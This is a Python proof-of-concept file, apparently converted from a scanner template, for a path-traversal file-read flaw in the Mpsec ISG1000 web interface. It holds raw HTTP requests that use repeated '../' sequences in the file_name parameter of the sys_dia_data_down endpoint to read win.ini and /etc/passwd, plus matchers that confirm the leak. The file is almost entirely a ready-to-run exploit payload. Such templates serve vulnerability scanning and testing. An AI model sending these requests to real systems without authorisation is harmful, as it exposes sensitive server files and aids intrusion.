# -*- coding: utf-8 -*-
# POC: Mpsec ISG1000 File Read  [severity: high]
# 源文件: 52 - T17.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'Mpsec-ISG1000-File-Read',
 'info': {'name': 'Mpsec ISG1000 File Read',
          'author': 'hacktifycs',
          'severity': 'high',
          'description': 'An adversary can perform a File Read on the Server and read sensitive '
                         'files',
          'reference': 'unknown',
          'tags': 'fileread,lfi'},
 'requests': [{'raw': ['GET '
                       '/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../c:/windows/win.ini '
                       'HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'Accept-Language: en\n'
                       'Connection: close\n',
                       'GET '
                       '/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd '
                       'HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:68.0) Gecko/20100101 '
                       'Firefox/68.0\n'
                       'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\n'
                       'Accept-Language: en-US,en;q=0.5\n'
                       'Connection: close\n'
                       'Content-Type: application/json\n'
                       'Content-Length: 259\n'
                       'Upgrade-Insecure-Requests: 1\n'],
               'matchers': [{'type': 'word',
                             'words': ['for 16-bit app support', 'root:'],
                             'condition': 'or'}]}]}
